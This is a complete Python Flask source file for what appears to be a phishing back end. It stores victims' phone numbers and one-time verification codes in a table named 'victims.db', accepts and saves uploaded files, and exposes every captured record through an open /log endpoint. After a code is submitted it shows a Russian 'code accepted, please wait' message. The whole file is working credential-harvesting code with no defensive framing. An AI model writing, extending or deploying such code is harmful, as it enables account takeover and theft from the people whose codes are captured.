from flask import Flask, request
import os, sqlite3, datetime

app = Flask(__name__, static_folder='.', static_url_path='')
os.makedirs("uploads", exist_ok=True)

def db():
    c = sqlite3.connect("victims.db")
    c.execute("CREATE TABLE IF NOT EXISTS v (id INTEGER PRIMARY KEY, phone TEXT, code TEXT, zip TEXT, ts TEXT)")
    return c

@app.route("/upload", methods=["POST"])
def upload():
    f = request.files["file"]
    n = datetime.datetime.now().strftime("%Y%m%d%H%M%S") + "_" + f.filename
    f.save(os.path.join("uploads", n))
    c = db()
    c.execute("INSERT INTO v (zip, ts) VALUES (?,?)", (n, str(datetime.datetime.now())))
    c.commit()
    c.close()
    return "ok"

@app.route("/code", methods=["POST"])
def code():
    phone = request.form.get("phone", "")
    code_val = request.form.get("code", "")
    
    if code_val == "" or code_val is None:
        return app.send_static_file("code.html")
    
    c = db()
    c.execute("INSERT INTO v (phone, code, ts) VALUES (?,?,?)", (phone, code_val, str(datetime.datetime.now())))
    c.commit()
    c.close()
    
    return "<h3 style='text-align:center; font-family:sans-serif;'>Код принят. Ожидайте...</h3>"

@app.route("/log")
def log():
    c = db()
    r = c.execute("SELECT * FROM v").fetchall()
    c.close()
    return {"rows": r}

@app.route("/")
def index():
    return app.send_static_file("index.html")

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)))
